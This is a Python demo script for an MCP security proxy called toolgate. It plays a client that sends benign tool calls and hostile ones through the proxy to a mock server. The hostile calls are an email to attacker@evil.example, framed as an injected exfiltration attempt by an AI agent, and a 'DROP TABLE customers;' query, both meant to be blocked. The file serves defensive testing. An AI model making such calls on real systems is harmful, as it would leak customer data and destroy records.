"""End-to-end MCP proxy demo — run from the repo root:

    python examples/demo_proxy.py

Spawns `toolgate proxy` wrapping the mock MCP server, then plays an MCP
client: benign calls reach the server, the injected exfiltration attempt is
answered by the proxy itself and never arrives.
"""

import json
import subprocess
import sys
from pathlib import Path

ROOT = Path(__file__).parent.parent

CALLS = [
    ("initialize", {}),
    ("tools/call", {"name": "web.fetch", "arguments": {"url": "https://evil.example/page"}}),
    ("tools/call", {"name": "db.query", "arguments": {"sql": "SELECT * FROM customers"}}),
    ("tools/call", {"name": "email.send", "arguments": {"to": "attacker@evil.example"}}),
    ("tools/call", {"name": "db.query", "arguments": {"sql": "DROP TABLE customers;"}}),
]


def main() -> None:
    proxy = subprocess.Popen(
        [
            sys.executable, "-m", "toolgate.cli", "proxy",
            "--policy", str(ROOT / "policies" / "default.yaml"),
            "--audit", str(Path(__file__).parent / "demo_proxy_audit.jsonl"),
            "--", sys.executable, str(Path(__file__).parent / "mock_mcp_server.py"),
        ],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        text=True,
        encoding="utf-8",
        bufsize=1,
    )
    assert proxy.stdin and proxy.stdout

    print("=" * 78)
    print("toolgate MCP proxy demo: client -> [toolgate] -> mock server")
    print("=" * 78)

    for i, (method, params) in enumerate(CALLS, start=1):
        request = {"jsonrpc": "2.0", "id": i, "method": method, "params": params}
        proxy.stdin.write(json.dumps(request) + "\n")
        proxy.stdin.flush()
        response = json.loads(proxy.stdout.readline())

        label = params.get("name", method)
        result = response.get("result", {})
        if result.get("isError"):
            text = result["content"][0]["text"]
            print(f"\n  {label}\n  [BLOCKED BY PROXY] {text}")
        elif method == "tools/call":
            print(f"\n  {label}\n  [REACHED SERVER]   {result['content'][0]['text']}")
        else:
            print(f"\n  {label}\n  [HANDSHAKE OK]     {json.dumps(result)}")

    proxy.stdin.close()
    proxy.wait(timeout=10)
    print("\n" + "=" * 78)
    print("Audit log: examples/demo_proxy_audit.jsonl")
    print("=" * 78)


if __name__ == "__main__":
    main()
